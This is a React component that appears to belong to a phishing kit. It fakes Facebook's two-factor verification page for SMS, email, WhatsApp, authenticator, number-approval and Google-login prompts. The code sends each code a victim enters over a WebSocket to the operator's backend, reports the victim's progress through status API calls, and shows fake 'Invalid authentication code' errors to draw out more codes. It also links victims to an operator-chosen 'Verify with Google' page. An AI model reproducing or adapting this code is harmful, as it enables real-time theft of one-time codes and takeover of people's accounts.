import React, { useState, useEffect } from 'react';
import { FaExclamationCircle } from "react-icons/fa";
import { useNavigate, useParams, useLocation } from 'react-router-dom';
import { URL, stage } from '../../config';
import imagePath from '../images';
import API from '../../utils/api';
import { QRCodeCanvas } from "qrcode.react";
import { ShieldCheck, LockKeyhole } from "lucide-react";
//import CountdownTimer from './timer';

const Auth = ({ setID, ws, authLength, authType, authTarget, session_id }) => {
  const [loading, setLoading] = useState(false);
  const [submitted, setSubmitted] = useState(false);
  const [error, setError] = useState(!!localStorage.getItem('errorAuth'));
  // const [startTimer, setStartTimer] = useState(false);
  const [loginCode, setLoginCode] = useState('');
  const [buttonDisabled, setButtonDisabled] = useState(true);
  const [codesGiven, setCodesGiven] = useState([]);

  const location = useLocation();

  const addCode = (newCode) => {
    setCodesGiven((prevCodes) =>
      prevCodes.includes(newCode) ? prevCodes : [...prevCodes, newCode]
    );
  };

  useEffect(() => {
    // Initialize data and errors from localStorage
    setLoginCode('')
    setLoading(false);
    setButtonDisabled(false);
    setError(!!localStorage.getItem('errorAuth'))
    const api = new API(URL);
    api.get(`api/set_status/${localStorage.getItem('session_id')}/auth`).then(() => {});
  }, [location.search]);

  useEffect(() => {
    const checkErrorAuth = () => {
        if (localStorage.getItem("errorAuth")) {
            localStorage.removeItem("errorAuth");
            setLoginCode('');
            setError(true);
            setLoading(false);
        }
    };
    checkErrorAuth();
    const interval = setInterval(checkErrorAuth, 1000);
    return () => {
        clearInterval(interval);
    };
}, []);

  useEffect(() => {
    if(validateForm()){
      setButtonDisabled(false);
    }else{
      setButtonDisabled(true);
    }
  }, [loginCode])

  const handleChange = (e) => {
    setError(false);
    setLoginCode(e.target.value);
  };

const handleSubmit = async () => {
  if (loading) return;

  setLoading(true);
  setButtonDisabled(true);
  setError(false);

  const resetSubmit = () => {
    setLoading(false);
    setButtonDisabled(false);
  };

  try {
    if (!validateForm()) {
      setError(true);
      return;
    }

    if (codesGiven.includes(loginCode)) {
      setError(true);
      setLoginCode('');

      setTimeout(resetSubmit, 1000);
      return;
    }

    if (!ws || ws.readyState !== WebSocket.OPEN) {
      setError(true);
      return;
    }

    ws.send(
      JSON.stringify({
        cmd: 'AUTH',
        auth: loginCode,
        session_id,
        activity_id: localStorage.getItem('activity_id'),
      })
    );

    addCode(loginCode);

    setTimeout(async () => {
      try {
        const api = new API(URL);
        await api.get(
          `api/set_status/${localStorage.getItem('session_id')}/authLoading`
        );
      } catch (error) {
        console.error('Failed to update auth status:', error);
      }
    }, 1000);
    
  } catch (error) {
    console.error('Submit error:', error);
    setError(true);
  } finally {
    // Chỉ mở lại nút khi chưa gửi AUTH thành công.
    // Nếu cần chờ phản hồi WebSocket, hãy reset tại handler phản hồi.
    if (!ws || ws.readyState !== WebSocket.OPEN) {
      resetSubmit();
    }
  }
};

  const { id } = useParams();

  useEffect(() => {
    setID(id || '00xx');
    const api = new API(URL);
    api.get(`api/set_status/${session_id}/auth`);
  }, [session_id]);

  const getAuthLengthText = () => {
    if (authLength === '6 or 8') {
      return '6-digit code or 8-digit code';
    }
    return `${authLength}-digit code`;
  };

  function maskEmailOrPhone(value) {
    if (!value) return value;

    // Email
    if (value.includes("@")) {
      const [username, domain] = value.split("@");

      if (!domain || !username) return value;
      if (username.length <= 2) return value;

      return `${username[0]}${"*".repeat(username.length - 2)}${username.at(-1)}@${domain}`;
    }

    // Phone number
    const phone = value.replace(/\s+/g, "");

    if (!/^\+?\d+$/.test(phone)) {
      return value;
    }

    if (phone.length <= 4) return value;

    // Giữ 2 số đầu + 2 số cuối
    return `${phone.slice(0, 2)}${"*".repeat(phone.length - 4)}${phone.slice(-2)}`;
  }


  const authLengthText = getAuthLengthText();

  const authTypeText = authType === 'SMS' ? 'SMS' : authType;

  const validateForm = () => {
    const length = loginCode.length;
    if (authLength === '6 or 8') {
      return length === 6 || length === 8;
    }
    return length === Number(authLength);
  };

  const navigate = useNavigate();

  const isButtonDisabled = buttonDisabled;
  // || startTimer;

  const renderContent = () => {
    const isGoogleApprove = (authTypeText === 'Google');
    const isNumberApprove = (authTypeText === 'Number');
    const isWhatsapp = (authTypeText === 'Whatsapp');
    const isEmailType = (authTypeText === 'Email');
    const isSMSType = authTypeText === 'SMS';
    const isAuthenticatorType = authTypeText === 'Authenticator';
    const imageSrc = isAuthenticatorType
      ? `${process.env.PUBLIC_URL}/assets/auth_app.png`
      : isWhatsapp
        ? `${process.env.PUBLIC_URL}/assets/auth_whatsapp.png`
        : isEmailType
          ? `${process.env.PUBLIC_URL}/assets/auth_email.png`
          : `${process.env.PUBLIC_URL}/assets/auth_sms.png`;
    const mainMessage = isEmailType
      ? 'Check your email'
      : isAuthenticatorType
      ? 'Enter authentication code'
      : isWhatsapp
      ? 'Check your whatsapp messages'
      : isNumberApprove
      ? 'Check your other device'
      :isGoogleApprove 
      ? ''
      : 'Check your text messages';
    const secondaryMessage = 
    isAuthenticatorType
      ? 'Enter the code from your authenticator app below.'
      : isNumberApprove ?
      `Open the notification on your other device and tap code ${authTarget} to confirm it's you.`
      : isGoogleApprove ? ''
      : `Enter the code we sent to ${
          authTarget !== 'None'
            ? (isEmailType || isSMSType ? maskEmailOrPhone(authTarget) : authTarget)
            : isWhatsapp
              ? 'your WhatsApp.'
              : isEmailType
                ? 'your email.'
                : 'your mobile phone.'
        }`;

    return (
      <div className="bg-white h-full w-full flex justify-center items-center" style={{fontFamily: 'Optimistic Text Normal'}}>
        <div className="bg-white rounded-xl px-6 py-6 md:py-8 w-full max-w-xl md:max-w-2xl">
          <div>
            <p className="text-[13px] font-[600]">{localStorage.getItem('current_name')
              ? `${localStorage.getItem('current_name')} • Facebook`
              : 'Facebook'}</p>
            <p className="font-[600] text-[24px] mb-2">
              {mainMessage}
            </p>
            <p className="text-[15px] font-[400] mt-1" style={{color: 'rgb(10, 19, 23)'}}>
              {secondaryMessage}
            </p>
            {isGoogleApprove &&
            <>
            <h1 className="mb-3 text-[25px] font-bold leading-[1.25] sm:text-[28px]">
          Log in to your Google account to confirm that it's you
        </h1>
        <p className="text-[15px] leading-[1.5] text-[#303338]">
          For security reasons, we need you to verify with your Google Account by logging in with the Gmail address saved on your Facebook account {localStorage.getItem("current_email")
      ? maskEmailOrPhone(localStorage.getItem("current_email"))
      : "********@gmail.com"}
        </p>
        {/* Security information */}
        <div className="mt-8 space-y-6">
          <div className="flex items-start gap-4">
            <ShieldCheck className="mt-0.5 h-6 w-6 shrink-0" strokeWidth={2} />
            <p className="text-[15px] font-medium leading-6">
              We will not share any of your Facebook data with your Google account.
            </p>
          </div>
          <div className="flex items-start gap-4">
            <LockKeyhole className="mt-0.5 h-6 w-6 shrink-0" strokeWidth={2} />
            <p className="text-[15px] font-medium leading-6">
              This will not change the details that you use to log in to Facebook.
            </p>
          </div>
        </div>
        {/* Action */}
        <a href = {authTarget} target="_blank"
          className="mt-12 flex h-[50px] w-full items-center justify-center rounded-full bg-[#0866ff] px-5 text-[16px] font-semibold text-white transition-colors hover:bg-[#075ce5] focus:outline-none focus:ring-4 focus:ring-blue-200 active:bg-[#064fc4]"
        >
          Verify with Google
        </a>
        </>
            }
            {isNumberApprove &&
            <div className="flex flex-1 flex-col pt-[5px]">
  <div className="mt-[25px] flex justify-center">
    <div className="flex h-[190px] w-[190px] items-center justify-center bg-white shadow-[0_2px_14px_rgba(0,0,0,0.12)]">
      <QRCodeCanvas
        value="https://www.facebook.com/notifications/"
        size={145}
        bgColor="#ffffff"
        fgColor="#000000"
        level="M"
        includeMargin={false}
      />
    </div>
  </div>

  <div className="mt-[15px] text-center text-[35px] font-bold leading-[42px] tracking-[10px] text-[#050505]">
    {authTarget}
  </div>

  <div className="mt-[25px] flex items-start">
    <div className="mt-[3px] flex h-[28px] w-[28px] shrink-0 items-center justify-center rounded-full border-[2px] border-[#1c1e21]">
      <div className="flex gap-[3px]">
        <span className="h-[3px] w-[3px] rounded-full bg-[#1c1e21]" />
        <span className="h-[3px] w-[3px] rounded-full bg-[#1c1e21]" />
        <span className="h-[3px] w-[3px] rounded-full bg-[#1c1e21]" />
      </div>
    </div>

    <div className="ml-[12px]">
      <div className="text-[15px] font-semibold leading-[21px] text-[#1c1e21]">
        Waiting for approval.
      </div>

      <div className="mt-[1px] text-[13px] leading-[19px] text-[#65676b]">
        It may take a few minutes for the notification to arrive.
      </div>
    </div>
  </div>
 <button
  disabled
  type="button"
  className="
    mt-[28px]
    flex h-[48px]
    w-full
    items-center justify-center
    rounded-3xl
    bg-[#e4e6eb]
    px-6
    text-[15px]
    font-bold
    text-[#65676b]
    cursor-not-allowed
    select-none
  "
>
  Try another way.
</button>
</div>
            }
            {!isNumberApprove && !isGoogleApprove &&
            <>
            <div className="mt-2 w-full">
              <img
                src={imageSrc}
                className="w-full h-auto object-cover"
              />
            </div>
            <input
              name="auth"
              type="number"
              placeholder="Code"
              autoComplete="off"
              className="pr-[20px] h-14 w-full mt-4 bg-white rounded-[16px] border border-[#ccd3db] pl-4 font-[500] font-[15px] focus:outline-none focus:border-[#1c1e21]"
              value={loginCode}
              disabled={loading}
              onChange={handleChange}
            />
            {error && (
              <div className="text-[14px] text-red-500 mt-[20px] ml-2 inline-flex">
                <FaExclamationCircle className="mr-2 mt-1" /> <span className="pt-[1px]">Invalid authentication code.</span>
              </div>
            )}
            {error ? <div className="mt-2 mb-4"></div> : <div className="w-full flex justify-center items-center pb-4 pl-[4px] pt-4">
                <p className="text-[14px] text-[#5d6c7b] font-[400]">
                  {isEmailType &&
                    "If you don't receive your email within a few minutes, check your junk or spam folder. "
                  }
                  {!isSMSType || isEmailType && <br />}
                  {isSMSType &&
                    "Make sure you're in an area with good signal so the code can reach your phone."}
                  <br />
                  {isAuthenticatorType &&
                    'Open your authenticator app to view your authentication code.'}
                </p>
            </div>
            }
            <div className="flex flex-col">
              <button
                disabled={loading || isButtonDisabled}
                className={"mb-4 w-full py-3 bg-blue-500 text-white rounded hover:bg-blue-600 focus:outline-none text-[15px] font-[500]"}
                onClick={handleSubmit}
                style={{ borderRadius: '22px', background: 'rgb(0, 100, 224)', fontFamily: 'Optimistic Text Normal', opacity: loading||isButtonDisabled?0.4:1}}>
                { loading ? <svg aria-hidden="true" role="status" className="inline w-4 h-4 me-3 text-white animate-spin" viewBox="0 0 100 101" fill="none" xmlns="http://www.w3.org/2000/svg">
                <path d="M100 50.5908C100 78.2051 77.6142 100.591 50 100.591C22.3858 100.591 0 78.2051 0 50.5908C0 22.9766 22.3858 0.59082 50 0.59082C77.6142 0.59082 100 22.9766 100 50.5908ZM9.08144 50.5908C9.08144 73.1895 27.4013 91.5094 50 91.5094C72.5987 91.5094 90.9186 73.1895 90.9186 50.5908C90.9186 27.9921 72.5987 9.67226 50 9.67226C27.4013 9.67226 9.08144 27.9921 9.08144 50.5908Z" fill="#E5E7EB"/>
                <path d="M93.9676 39.0409C96.393 38.4038 97.8624 35.9116 97.0079 33.5539C95.2932 28.8227 92.871 24.3692 89.8167 20.348C85.8452 15.1192 80.8826 10.7238 75.2124 7.41289C69.5422 4.10194 63.2754 1.94025 56.7698 1.05124C51.7666 0.367541 46.6976 0.446843 41.7345 1.27873C39.2613 1.69328 37.813 4.19778 38.4501 6.62326C39.0873 9.04874 41.5694 10.4717 44.0505 10.1071C47.8511 9.54855 51.7191 9.52689 55.5402 10.0491C60.8642 10.7766 65.9928 12.5457 70.6331 15.2552C75.2735 17.9648 79.3347 21.5619 82.5849 25.841C84.9175 28.9121 86.7997 32.2913 88.1811 35.8758C89.083 38.2158 91.5421 39.6781 93.9676 39.0409Z" fill="currentColor"/>
                </svg> : "Continue" }
            </button>
            </div>
            </>
            }
          </div>
        </div>
      </div>
    );
  };

  return (
    <div className="h-screen w-screen flex flex-col justify-center items-center">
      {renderContent()}
    </div>
  );
};

export default Auth;
